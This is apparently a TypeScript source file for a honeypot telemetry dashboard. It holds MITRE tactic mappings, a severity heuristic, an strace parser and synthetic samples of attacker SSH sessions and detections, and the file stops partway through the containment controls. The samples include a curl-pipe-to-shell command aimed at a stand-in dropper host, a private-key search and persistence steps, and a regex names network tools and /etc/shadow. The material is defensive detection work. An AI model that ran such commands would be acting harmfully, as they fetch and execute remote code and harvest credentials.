import type {
  AuthEventRecord,
  CommandTelemetry,
  ContainmentControl,
  DetectionRecord,
  NetworkAttemptRecord,
  NextTactic,
  RiskSeverity,
  SessionMode,
  SessionRecord,
  StorageStatusSummary,
  SyscallLine,
  TechniqueSummary,
  TelemetryDataset,
  TraceStatus,
} from "../types/telemetry";

export const MITRE_TACTICS: Record<string, { name: string; tone: "teal" | "coral" | "amber" | "lilac" | "sage" }> = {
  TA0001: { name: "Initial Access", tone: "amber" },
  TA0002: { name: "Execution", tone: "coral" },
  TA0003: { name: "Persistence", tone: "lilac" },
  TA0004: { name: "Privilege Escalation", tone: "coral" },
  TA0005: { name: "Defense Evasion", tone: "amber" },
  TA0006: { name: "Credential Access", tone: "amber" },
  TA0007: { name: "Discovery", tone: "teal" },
  TA0008: { name: "Lateral Movement", tone: "coral" },
  TA0009: { name: "Collection", tone: "lilac" },
  TA0010: { name: "Exfiltration", tone: "coral" },
  TA0011: { name: "Command and Control", tone: "coral" },
  TA0040: { name: "Impact", tone: "coral" },
};

export function tacticName(tacticId: string | null | undefined, fallback?: string | null): string {
  if (!tacticId) return "Unknown";
  return fallback || MITRE_TACTICS[tacticId]?.name || tacticId;
}

export function tacticTone(tacticId: string): "teal" | "coral" | "amber" | "lilac" | "sage" {
  return MITRE_TACTICS[tacticId]?.tone ?? "teal";
}

export function inferSeverity(tacticId: string, confidence: number, cmd: string, hasRawEncoding: boolean): RiskSeverity {
  const highImpactTactics = new Set(["TA0002", "TA0004", "TA0010", "TA0011", "TA0040"]);
  const elevatedTactics = new Set(["TA0003", "TA0005", "TA0006", "TA0008", "TA0009"]);
  const riskyCmd = /\b(curl|wget|nc|ncat|python3?|bash\s+-c|chmod\s+\+x|ssh-keygen|authorized_keys|sudo|su\b|\/etc\/shadow)\b/i.test(cmd);

  if (highImpactTactics.has(tacticId) && (confidence >= 0.72 || riskyCmd)) return "critical";
  if (highImpactTactics.has(tacticId) || (elevatedTactics.has(tacticId) && (confidence >= 0.75 || hasRawEncoding || riskyCmd))) {
    return "high";
  }
  if (elevatedTactics.has(tacticId) || hasRawEncoding || riskyCmd) return "medium";
  return "low";
}

const SEVERITY_RANK: Record<RiskSeverity, number> = {
  critical: 4,
  high: 3,
  medium: 2,
  low: 1,
};

export function compareSeverity(a: RiskSeverity, b: RiskSeverity): number {
  return SEVERITY_RANK[b] - SEVERITY_RANK[a];
}

export function formatUtcTime(iso: string): string {
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return iso.slice(11, 19) || iso;
  return d.toISOString().slice(11, 19);
}

export function formatUtcStamp(iso: string): string {
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return iso;
  return `${d.toISOString().slice(0, 10)} ${d.toISOString().slice(11, 19)} UTC`;
}

export function classifySyscall(syscall: string): SyscallLine["category"] {
  if (/^(execve|execveat|clone|clone3|vfork|fork|wait4|waitid|exit_group|prctl)$/.test(syscall)) return "process";
  if (/^(openat|openat2|read|write|statx|newfstatat|faccessat|unlinkat|chmod|fchmodat|mkdir|getdents64)$/.test(syscall)) {
    return "file";
  }
  if (/^(socket|connect|sendto|sendmsg|sendmmsg|recvfrom|recvmsg|getsockopt|poll|ppoll|getaddrinfo|bind)$/.test(syscall)) {
    return "network";
  }
  return "other";
}

export function parseStraceLine(line: string, lineNumber?: number): SyscallLine | null {
  const trimmed = line.trim();
  if (!trimmed || trimmed.startsWith("---") || trimmed.startsWith("+++") || trimmed.startsWith("[blackspider]")) {
    return null;
  }
  // Supports both `pid syscall(args) = result` and `strace -f -ttt` `pid unix_ts syscall(args) = result`.
  const match = trimmed.match(/^(\d+)\s+(?:\d+\.\d+\s+)?([a-zA-Z0-9_]+)\((.*)\)\s+=\s+(.+)$/);
  if (!match) {
    return {
      pid: 0,
      syscall: "trace",
      args: trimmed,
      result: "",
      category: "other",
      ...(lineNumber !== undefined ? { lineNumber } : {}),
    };
  }
  const pid = Number(match[1]) || 0;
  const syscall = match[2] || "unknown";
  const args = match[3] || "";
  const result = match[4] || "";

  return {
    pid,
    syscall,
    args,
    result,
    category: classifySyscall(syscall),
    ...(lineNumber !== undefined ? { lineNumber } : {}),
  };
}

function makeSyscallSet(entries: Array<[number, string, string, string]>): SyscallLine[] {
  return entries.map(([pid, syscall, args, result], idx) => ({
    pid,
    syscall,
    args,
    result,
    category: classifySyscall(syscall),
    lineNumber: idx + 1,
  }));
}

const SAMPLE_EVENTS_SEED: Array<Omit<CommandTelemetry, "id" | "severity" | "raw_jsonl">> = [
  {
    command_id: "1a22ae6fdd5-4d68-c0001",
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:18:11.104210Z",
    end_ts: "2026-12-03T14:18:11.119000Z",
    duration_ms: 15,
    analyzed_at: "2026-12-03T14:18:11.618902Z",
    src_ip: "203.0.113.45",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "uname -a",
    raw: "dW5hbWUgLWE=",
    encoding: "base64",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 2140,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae6fdd5-4d68-c0001",
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9412,
    likely_next_tactics: [
      { tactic_id: "TA0002", probability: 0.44 },
      { tactic_id: "TA0006", probability: 0.31 },
      { tactic_id: "TA0004", probability: 0.16 },
    ],
    possible_techniques: [
      {
        technique_id: "T1082",
        name: "System Information Discovery",
        description: "Adversaries may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, and architecture.",
      },
      {
        technique_id: "T1033",
        name: "System Owner/User Discovery",
        description: "Adversaries may attempt to identify the primary user, currently logged in user, or set of users occupying a system.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9412,
      TA0002: 0.0318,
      TA0006: 0.0145,
      TA0004: 0.0079,
      TA0003: 0.0046,
    },
    syscalls: makeSyscallSet([
      [4102, "execve", '"/bin/bash", ["/bin/bash", "-c", "uname -a"], 0x7ffc81a0', "0"],
      [4103, "execve", '"/usr/bin/uname", ["uname", "-a"], 0x55a9c120', "0"],
      [4103, "uname", '{sysname="Linux", nodename="web-prod-01", release="6.8.0"}', "0"],
      [4103, "write", '1, "Linux web-prod-01 6.8.0-45-generic x86_64 GNU/Linux\\n", 51', "51"],
    ]),
  },
  {
    command_id: "1a22ae6fdd5-4d68-c0002",
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:19:03.482011Z",
    end_ts: "2026-12-03T14:19:03.499000Z",
    duration_ms: 17,
    analyzed_at: "2026-12-03T14:19:04.012440Z",
    src_ip: "203.0.113.45",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "cat /etc/passwd",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 1920,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae6fdd5-4d68-c0002",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.8924,
    likely_next_tactics: [
      { tactic_id: "TA0006", probability: 0.48 },
      { tactic_id: "TA0002", probability: 0.34 },
      { tactic_id: "TA0004", probability: 0.12 },
    ],
    possible_techniques: [
      {
        technique_id: "T1087.001",
        name: "Account Discovery: Local Account",
        description: "Adversaries may attempt to get a listing of local system accounts via /etc/passwd and standard enumeration utilities.",
      },
    ],
    session_progression: ["TA0007", "TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.8924,
      TA0006: 0.0681,
      TA0002: 0.0215,
      TA0004: 0.0112,
      TA0003: 0.0068,
    },
    syscalls: makeSyscallSet([
      [4118, "execve", '"/usr/bin/cat", ["cat", "/etc/passwd"], 0x55a9c180', "0"],
      [4118, "openat", 'AT_FDCWD, "/etc/passwd", O_RDONLY', "3"],
      [4118, "read", '3, "root:x:0:0:root:/root:/bin/bash\\n...", 1482', "1482"],
      [4118, "write", '1, "root:x:0:0:root:/root:/bin/bash\\n...", 1482', "1482"],
    ]),
  },
  {
    command_id: "1a22ae6fdd5-4d68-c0003",
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:20:51.908771Z",
    end_ts: "2026-12-03T14:20:53.930000Z",
    duration_ms: 2021,
    analyzed_at: "2026-12-03T14:20:54.404119Z",
    src_ip: "203.0.113.45",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/tmp",
    cmd: "curl -fsSL http://dropper.attacker.example/init.sh | sh",
    exit_code: 28,
    trace_status: "captured",
    trace_bytes: 3480,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae6fdd5-4d68-c0003",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0002",
    predicted_tactic_name: "Execution",
    confidence: 0.9638,
    likely_next_tactics: [
      { tactic_id: "TA0003", probability: 0.46 },
      { tactic_id: "TA0004", probability: 0.33 },
      { tactic_id: "TA0011", probability: 0.17 },
    ],
    possible_techniques: [
      {
        technique_id: "T1059.004",
        name: "Command and Scripting Interpreter: Unix Shell",
        description: "Adversaries may abuse Unix shell commands and scripts piped directly from remote payloads for execution.",
      },
      {
        technique_id: "T1105",
        name: "Ingress Tool Transfer",
        description: "Adversaries may transfer tools or staging scripts from an external system into a compromised environment.",
      },
    ],
    session_progression: ["TA0007", "TA0007", "TA0002"],
    all_tactic_probabilities: {
      TA0002: 0.9638,
      TA0011: 0.0211,
      TA0003: 0.0089,
      TA0004: 0.0041,
      TA0007: 0.0021,
    },
    syscalls: makeSyscallSet([
      [4140, "execve", '"/usr/bin/curl", ["curl", "-fsSL", "http://dropper.attacker.example/init.sh"], ...', "0"],
      [4140, "socket", "AF_INET, SOCK_DGRAM|SOCK_CLOEXEC, IPPROTO_UDP", "3"],
      [4140, "connect", '3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.11")}, 16', "0"],
      [4140, "poll", '[{fd=3, events=POLLIN}], 1, 1000', "0 (Timeout)"],
      [4140, "socket", "AF_INET, SOCK_STREAM|SOCK_NONBLOCK, IPPROTO_TCP", "4"],
      [4140, "connect", '4, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("198.51.100.44")}, 16', "-1 ETIMEDOUT (Connection timed out)"],
      [4140, "exit_group", "28", "?"],
    ]),
  },
  {
    command_id: "1a22ae6fdd5-4d68-c0004",
    session_id: "1a22ae6fdd5-4d68",
    command_ts: "2026-12-03T14:22:08.312554Z",
    end_ts: "2026-12-03T14:22:08.326000Z",
    duration_ms: 14,
    analyzed_at: "2026-12-03T14:22:08.902330Z",
    src_ip: "203.0.113.45",
    src_port: 51422,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "mkdir -p ~/.ssh && chmod 700 ~/.ssh",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 1640,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae6fdd5-4d68-c0004",
    previous_tactic: "TA0002",
    predicted_tactic_id: "TA0003",
    predicted_tactic_name: "Persistence",
    confidence: 0.8715,
    likely_next_tactics: [
      { tactic_id: "TA0004", probability: 0.42 },
      { tactic_id: "TA0005", probability: 0.31 },
      { tactic_id: "TA0007", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1098.004",
        name: "Account Manipulation: SSH Authorized Keys",
        description: "Adversaries may modify ~/.ssh/authorized_keys to maintain persistence on Linux systems across password changes.",
      },
    ],
    session_progression: ["TA0007", "TA0007", "TA0002", "TA0003"],
    all_tactic_probabilities: {
      TA0003: 0.8715,
      TA0004: 0.0642,
      TA0005: 0.0410,
      TA0002: 0.0158,
      TA0007: 0.0075,
    },
    syscalls: makeSyscallSet([
      [4161, "execve", '"/usr/bin/mkdir", ["mkdir", "-p", "/home/deploy/.ssh"], ...', "0"],
      [4161, "mkdir", '"/home/deploy/.ssh", 0777', "0"],
      [4162, "execve", '"/usr/bin/chmod", ["chmod", "700", "/home/deploy/.ssh"], ...', "0"],
      [4162, "fchmodat", 'AT_FDCWD, "/home/deploy/.ssh", 0700', "0"],
    ]),
  },
  {
    command_id: "1a22ae5c910-4b11-c0001",
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:12:40.004120Z",
    end_ts: "2026-12-03T14:12:40.019000Z",
    duration_ms: 15,
    analyzed_at: "2026-12-03T14:12:40.519842Z",
    src_ip: "198.51.100.88",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "ls -la",
    raw: "6c73202d6c61",
    encoding: "hex",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 1410,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae5c910-4b11-c0001",
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9188,
    likely_next_tactics: [
      { tactic_id: "TA0006", probability: 0.45 },
      { tactic_id: "TA0002", probability: 0.32 },
      { tactic_id: "TA0004", probability: 0.13 },
    ],
    possible_techniques: [
      {
        technique_id: "T1083",
        name: "File and Directory Discovery",
        description: "Adversaries may enumerate files and directories to find sensitive configuration, credentials, or scripts.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9188,
      TA0006: 0.0442,
      TA0002: 0.0229,
      TA0004: 0.0091,
      TA0003: 0.0050,
    },
    syscalls: makeSyscallSet([
      [3901, "execve", '"/usr/bin/ls", ["ls", "-la"], 0x55a9c000', "0"],
      [3901, "openat", 'AT_FDCWD, "/home/deploy", O_RDONLY|O_NONBLOCK|O_DIRECTORY', "3"],
      [3901, "getdents64", "3, 0x55d8b210, 32768", "168"],
    ]),
  },
  {
    command_id: "1a22ae5c910-4b11-c0002",
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:15:02.774901Z",
    end_ts: "2026-12-03T14:15:02.860000Z",
    duration_ms: 85,
    analyzed_at: "2026-12-03T14:15:03.228411Z",
    src_ip: "198.51.100.88",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "find / -name '*.pem' -o -name 'id_rsa' 2>/dev/null",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 4920,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae5c910-4b11-c0002",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0006",
    predicted_tactic_name: "Credential Access",
    confidence: 0.9274,
    likely_next_tactics: [
      { tactic_id: "TA0008", probability: 0.41 },
      { tactic_id: "TA0004", probability: 0.34 },
      { tactic_id: "TA0010", probability: 0.16 },
    ],
    possible_techniques: [
      {
        technique_id: "T1552.004",
        name: "Unsecured Credentials: Private Keys",
        description: "Adversaries may search compromised hosts for private SSH or TLS key files such as id_rsa and *.pem.",
      },
    ],
    session_progression: ["TA0007", "TA0006"],
    all_tactic_probabilities: {
      TA0006: 0.9274,
      TA0007: 0.0498,
      TA0008: 0.0114,
      TA0004: 0.0078,
      TA0010: 0.0036,
    },
    syscalls: makeSyscallSet([
      [3928, "execve", '"/usr/bin/find", ["find", "/", "-name", "*.pem", ...], ...', "0"],
      [3928, "openat", 'AT_FDCWD, "/etc/ssl/private", O_RDONLY|O_DIRECTORY', "-1 EACCES (Permission denied)"],
      [3928, "openat", 'AT_FDCWD, "/var/log/sysstat", O_RDONLY|O_DIRECTORY', "-1 EACCES (Permission denied)"],
    ]),
  },
  {
    command_id: "1a22ae5c910-4b11-c0003",
    session_id: "1a22ae5c910-4b11",
    command_ts: "2026-12-03T14:16:28.118322Z",
    end_ts: "2026-12-03T14:16:28.145000Z",
    duration_ms: 27,
    analyzed_at: "2026-12-03T14:16:28.609815Z",
    src_ip: "198.51.100.88",
    src_port: 49814,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "sudo -l",
    exit_code: 1,
    trace_status: "captured",
    trace_bytes: 1280,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae5c910-4b11-c0003",
    previous_tactic: "TA0006",
    predicted_tactic_id: "TA0004",
    predicted_tactic_name: "Privilege Escalation",
    confidence: 0.9041,
    likely_next_tactics: [
      { tactic_id: "TA0002", probability: 0.46 },
      { tactic_id: "TA0003", probability: 0.28 },
      { tactic_id: "TA0005", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1548.003",
        name: "Abuse Elevation Control Mechanism: Sudo and Sudo Caching",
        description: "Adversaries may check sudoers rules via sudo -l to identify commands runnable with elevated privileges.",
      },
    ],
    session_progression: ["TA0007", "TA0006", "TA0004"],
    all_tactic_probabilities: {
      TA0004: 0.9041,
      TA0007: 0.0562,
      TA0006: 0.0234,
      TA0002: 0.0110,
      TA0005: 0.0053,
    },
    syscalls: makeSyscallSet([
      [3944, "execve", '"/usr/bin/sudo", ["sudo", "-l"], ...', "0"],
      [3944, "prctl", "PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0", "1"],
      [3944, "write", '2, "sudo: The \\"no new privileges\\" flag is set, which prevents sudo from running as root.\\n", 88', "88"],
    ]),
  },
  {
    command_id: "1a22ae441f2-48e0-c0001",
    session_id: "1a22ae441f2-48e0",
    command_ts: "2026-12-03T14:04:19.650112Z",
    end_ts: "2026-12-03T14:04:19.690000Z",
    duration_ms: 40,
    analyzed_at: "2026-12-03T14:04:20.118400Z",
    src_ip: "192.0.2.77",
    src_port: 37910,
    user: "deploy",
    mode: "exec",
    cwd: "/home/deploy",
    cmd: "python3 -c 'import socket; print(socket.gethostname())'",
    exit_code: 0,
    trace_status: "captured",
    trace_bytes: 2890,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae441f2-48e0-c0001",
    previous_tactic: null,
    predicted_tactic_id: "TA0002",
    predicted_tactic_name: "Execution",
    confidence: 0.8460,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.51 },
      { tactic_id: "TA0011", probability: 0.27 },
      { tactic_id: "TA0003", probability: 0.14 },
    ],
    possible_techniques: [
      {
        technique_id: "T1059.006",
        name: "Command and Scripting Interpreter: Python",
        description: "Adversaries may abuse Python one-liners over non-interactive SSH exec channels for lightweight host checks or payload staging.",
      },
    ],
    session_progression: ["TA0002"],
    all_tactic_probabilities: {
      TA0002: 0.8460,
      TA0007: 0.1045,
      TA0011: 0.0281,
      TA0006: 0.0132,
      TA0003: 0.0082,
    },
    syscalls: makeSyscallSet([
      [3711, "execve", '"/usr/bin/python3", ["python3", "-c", "import socket; ..."], ...', "0"],
      [3711, "uname", '{sysname="Linux", nodename="web-prod-01", release="6.8.0"}', "0"],
      [3711, "write", '1, "web-prod-01\\n", 12', "12"],
    ]),
  },
  {
    command_id: "1a22ae310b4-46c2-c0001",
    session_id: "1a22ae310b4-46c2",
    command_ts: "2026-12-03T13:51:04.221900Z",
    end_ts: "2026-12-03T13:51:04.230000Z",
    duration_ms: 8,
    analyzed_at: "2026-12-03T13:51:04.781024Z",
    src_ip: "198.51.100.14",
    src_port: 60218,
    user: "deploy",
    mode: "interactive",
    cwd: "/home/deploy",
    cmd: "ps aux",
    exit_code: 0,
    trace_status: "simulated_persona",
    trace_bytes: 0,
    trace_truncated: false,
    previous_tactic: null,
    predicted_tactic_id: "TA0007",
    predicted_tactic_name: "Discovery",
    confidence: 0.9510,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.42 },
      { tactic_id: "TA0002", probability: 0.36 },
      { tactic_id: "TA0006", probability: 0.15 },
    ],
    possible_techniques: [
      {
        technique_id: "T1057",
        name: "Process Discovery",
        description: "Adversaries may attempt to get information about running processes to orient themselves after login.",
      },
    ],
    session_progression: ["TA0007"],
    all_tactic_probabilities: {
      TA0007: 0.9510,
      TA0002: 0.0241,
      TA0006: 0.0149,
      TA0004: 0.0061,
      TA0003: 0.0039,
    },
    syscalls: [],
  },
  {
    command_id: "1a22ae310b4-46c2-c0002",
    session_id: "1a22ae310b4-46c2",
    command_ts: "2026-12-03T13:52:19.018441Z",
    end_ts: "2026-12-03T13:52:19.035000Z",
    duration_ms: 17,
    analyzed_at: "2026-12-03T13:52:19.512380Z",
    src_ip: "198.51.100.14",
    src_port: 60218,
    user: "deploy",
    mode: "interactive",
    cwd: "/var/log",
    cmd: "ls -la /var/log/sysstat",
    exit_code: 2,
    trace_status: "captured",
    trace_bytes: 1120,
    trace_truncated: false,
    trace_ref: "clean_syscalls.jsonl#1a22ae310b4-46c2-c0002",
    previous_tactic: "TA0007",
    predicted_tactic_id: "TA0005",
    predicted_tactic_name: "Defense Evasion",
    confidence: 0.8125,
    likely_next_tactics: [
      { tactic_id: "TA0007", probability: 0.39 },
      { tactic_id: "TA0002", probability: 0.32 },
      { tactic_id: "TA0004", probability: 0.18 },
    ],
    possible_techniques: [
      {
        technique_id: "T1070.002",
        name: "Indicator Removal: Clear Linux or Mac System Logs",
        description: "Adversaries may inspect system log directories prior to attempting indicator removal or tampering.",
      },
    ],
    session_progression: ["TA0007", "TA0005"],
    all_tactic_probabilities: {
      TA0005: 0.8125,
      TA0007: 0.1280,
      TA0006: 0.0315,
      TA0003: 0.0172,
      TA0002: 0.0108,
    },
    syscalls: makeSyscallSet([
      [3541, "execve", '"/usr/bin/ls", ["ls", "-la", "/var/log/sysstat"], ...', "0"],
      [3541, "openat", 'AT_FDCWD, "/var/log/sysstat", O_RDONLY|O_NONBLOCK|O_DIRECTORY', "-1 EACCES (Permission denied)"],
      [3541, "write", '2, "ls: cannot open directory \'/var/log/sysstat\': Permission denied\\n", 64', "64"],
    ]),
  },
];

const SAMPLE_AUTH_EVENTS: AuthEventRecord[] = [
  {
    schema_version: 1,
    ts: "2026-12-03T14:17:52.000000Z",
    event_id: "auth-s1-f1",
    src_ip: "203.0.113.45",
    src_port: 51418,
    username: "admin",
    auth_result: "failed",
    auth_method: "password",
    sshd_pid: 401,
    invalid_user: true,
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:17:58.000000Z",
    event_id: "auth-s1-f2",
    src_ip: "203.0.113.45",
    src_port: 51419,
    username: "deploy",
    auth_result: "failed",
    auth_method: "password",
    sshd_pid: 402,
    invalid_user: false,
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:18:04.000000Z",
    event_id: "auth-s1-ok",
    src_ip: "203.0.113.45",
    src_port: 51422,
    username: "deploy",
    auth_result: "success",
    auth_method: "password",
    session_id: "1a22ae6fdd5-4d68",
    sshd_pid: 403,
    preauth: false,
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:12:35.000000Z",
    event_id: "auth-s2-ok",
    src_ip: "198.51.100.88",
    src_port: 49814,
    username: "deploy",
    auth_result: "success",
    auth_method: "password",
    session_id: "1a22ae5c910-4b11",
    sshd_pid: 388,
    preauth: false,
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:04:18.000000Z",
    event_id: "auth-s3-ok",
    src_ip: "192.0.2.77",
    src_port: 37910,
    username: "deploy",
    auth_result: "success",
    auth_method: "password",
    session_id: "1a22ae441f2-48e0",
    sshd_pid: 370,
    preauth: false,
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:04:21.000000Z",
    event_id: "auth-s3-end",
    src_ip: "192.0.2.77",
    src_port: 37910,
    username: "deploy",
    auth_result: "session_end",
    session_id: "1a22ae441f2-48e0",
    auth_event_id: "auth-s3-ok",
    reason: "session_end",
    commands: 1,
    duration_ms: 3000,
  },
];

const SAMPLE_NETWORK_ATTEMPTS: NetworkAttemptRecord[] = [
  {
    schema_version: 1,
    ts: "2026-12-03T14:20:52.100000Z",
    source: "syscall_trace",
    session_id: "1a22ae6fdd5-4d68",
    command_id: "1a22ae6fdd5-4d68-c0003",
    pid: 4140,
    process: "curl",
    exe: "/usr/bin/curl",
    syscall: "sendmmsg",
    family: "AF_INET",
    protocol: "dns",
    dst_host: "dropper.attacker.example",
    dst_ip: "127.0.0.11",
    dst_port: 53,
    dns_query: "dropper.attacker.example",
    dns_qtype: "A",
    outcome: "timed_out",
    result: "0 (poll Timeout)",
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:20:53.800000Z",
    source: "syscall_trace",
    session_id: "1a22ae6fdd5-4d68",
    command_id: "1a22ae6fdd5-4d68-c0003",
    pid: 4140,
    process: "curl",
    exe: "/usr/bin/curl",
    syscall: "connect",
    family: "AF_INET",
    protocol: "tcp",
    dst_host: "dropper.attacker.example",
    dst_ip: "198.51.100.44",
    dst_port: 80,
    outcome: "timed_out",
    result: "-1 ETIMEDOUT (Connection timed out)",
  },
];

const SAMPLE_DETECTIONS: DetectionRecord[] = [
  {
    schema_version: 1,
    ts: "2026-12-03T14:18:11.104210Z",
    detection_id: "det-1a22ae6fdd5-4d68-BS-OBF-001",
    rule_id: "BS-OBF-001",
    rule_version: "1.0.0",
    mitre_data_version: "ATT&CK-Enterprise-Linux-v15.1",
    title: "Encoded or obfuscated command execution",
    severity: "medium",
    confidence: 0.80,
    confidence_tier: "moderate",
    confidence_rationale: "Base64-encoded command decoded to 'uname -a' prior to execution",
    supporting_event_ids: ["1a22ae6fdd5-4d68-c0001"],
    evidence: [
      { source: "command", event_id: "1a22ae6fdd5-4d68-c0001", command_id: "1a22ae6fdd5-4d68-c0001", detail: "raw=dW5hbWUgLWE= -> uname -a" },
    ],
    tactic_ids: ["TA0005"],
    technique_ids: ["T1027.010"],
    attribution_specificity: "exact_technique",
    session_id: "1a22ae6fdd5-4d68",
    campaign_key: "src:203.0.113.45",
    src_ip: "203.0.113.45",
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:20:53.930000Z",
    detection_id: "det-1a22ae6fdd5-4d68-BS-C2-001",
    rule_id: "BS-C2-001",
    rule_version: "1.0.0",
    mitre_data_version: "ATT&CK-Enterprise-Linux-v15.1",
    title: "External payload download or outbound callback attempt",
    severity: "high",
    confidence: 0.92,
    confidence_tier: "high",
    confidence_rationale: "Corroborated curl execve, blocked DNS lookup (127.0.0.11 sinkhole), and timed-out outbound TCP connect",
    supporting_event_ids: ["1a22ae6fdd5-4d68-c0003"],
    evidence: [
      { source: "command", event_id: "1a22ae6fdd5-4d68-c0003", command_id: "1a22ae6fdd5-4d68-c0003", detail: "curl -fsSL http://dropper.attacker.example/init.sh | sh" },
      { source: "network_attempts", event_id: "1a22ae6fdd5-4d68-c0003", command_id: "1a22ae6fdd5-4d68-c0003", detail: "TimedOut dns dropper.attacker.example (127.0.0.11:53)" },
    ],
    tactic_ids: ["TA0011", "TA0002"],
    technique_ids: ["T1105", "T1059.004"],
    attribution_specificity: "exact_technique",
    session_id: "1a22ae6fdd5-4d68",
    campaign_key: "src:203.0.113.45",
    src_ip: "203.0.113.45",
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:22:08.312554Z",
    detection_id: "det-1a22ae6fdd5-4d68-BS-PERS-001",
    rule_id: "BS-PERS-001",
    rule_version: "1.0.0",
    mitre_data_version: "ATT&CK-Enterprise-Linux-v15.1",
    title: "SSH persistence or startup artifact modification",
    severity: "high",
    confidence: 0.88,
    confidence_tier: "high",
    confidence_rationale: "Directory creation and 0700 permission setup on ~/.ssh corroborated by strace mkdir/fchmodat",
    supporting_event_ids: ["1a22ae6fdd5-4d68-c0004"],
    evidence: [
      { source: "command", event_id: "1a22ae6fdd5-4d68-c0004", command_id: "1a22ae6fdd5-4d68-c0004", detail: "mkdir -p ~/.ssh && chmod 700 ~/.ssh" },
    ],
    tactic_ids: ["TA0003"],
    technique_ids: ["T1098.004"],
    attribution_specificity: "exact_technique",
    session_id: "1a22ae6fdd5-4d68",
    campaign_key: "src:203.0.113.45",
    src_ip: "203.0.113.45",
  },
  {
    schema_version: 1,
    ts: "2026-12-03T14:16:28.118322Z",
    detection_id: "det-1a22ae5c910-4b11-BS-CRED-001",
    rule_id: "BS-CRED-001",
    rule_version: "1.0.0",
    mitre_data_version: "ATT&CK-Enterprise-Linux-v15.1",
    title: "Sensitive credential store or secret harvesting attempt",
    severity: "high",
    confidence: 0.87,
    confidence_tier: "high",
    confidence_rationale: "Recursive private key search (*.pem / id_rsa) followed by sudo -l privilege check",
    supporting_event_ids: ["1a22ae5c910-4b11-c0002", "1a22ae5c910-4b11-c0003"],
    evidence: [
      { source: "command", event_id: "1a22ae5c910-4b11-c0002", command_id: "1a22ae5c910-4b11-c0002", detail: "find / -name '*.pem' -o -name 'id_rsa'" },
    ],
    tactic_ids: ["TA0006"],
    technique_ids: ["T1552.004"],
    attribution_specificity: "exact_technique",
    session_id: "1a22ae5c910-4b11",
    campaign_key: "src:198.51.100.88",
    src_ip: "198.51.100.88",
  },
];

export const CONTAINMENT_CONTROLS: ContainmentControl[] = [
  {
    id: "ssh-forwarding",
    layer: "ssh-daemon",
    control: "SSH forwarding, root login & key persistence disabled",
    enforcedValue: "AllowTcpForwarding no · PubkeyAuthentication no · SyslogFacility AUTH",
    scope: "honeypot/Dockerfile (10-server.conf) & auth-logger",
    status: "enforced",
    detail: "Blocks TCP, Unix streamlocal, agent, X11, and tunnel forwarding; auth-logger captures sshd /dev/log into 0640 root:telemetry auth.jsonl without ever logging passwords.",
  },
  {
    id: "fake-shell",
    layer: "honeypot",
    control: "Instrumented login shell & Northstar persona boundary",
    enforcedValue: "strace -f -ttt · 4 MiB cap · TraceEnvelope JSONL",
    scope: "src/shell.rs & src/persona.rs (/usr/local/bin/bash)",
    status: "enforced",
    detail: "Pre-execution command logging fails closed; real commands emit bounded TraceEnvelope chunks to syscalls.jsonl while read-only status commands simulate the Northstar web server in-process.",
  },
  {
    id: "honeypot-runtime",
    layer: "honeypot",
    control: "Minimal capability & read-only rootfs sandbox",
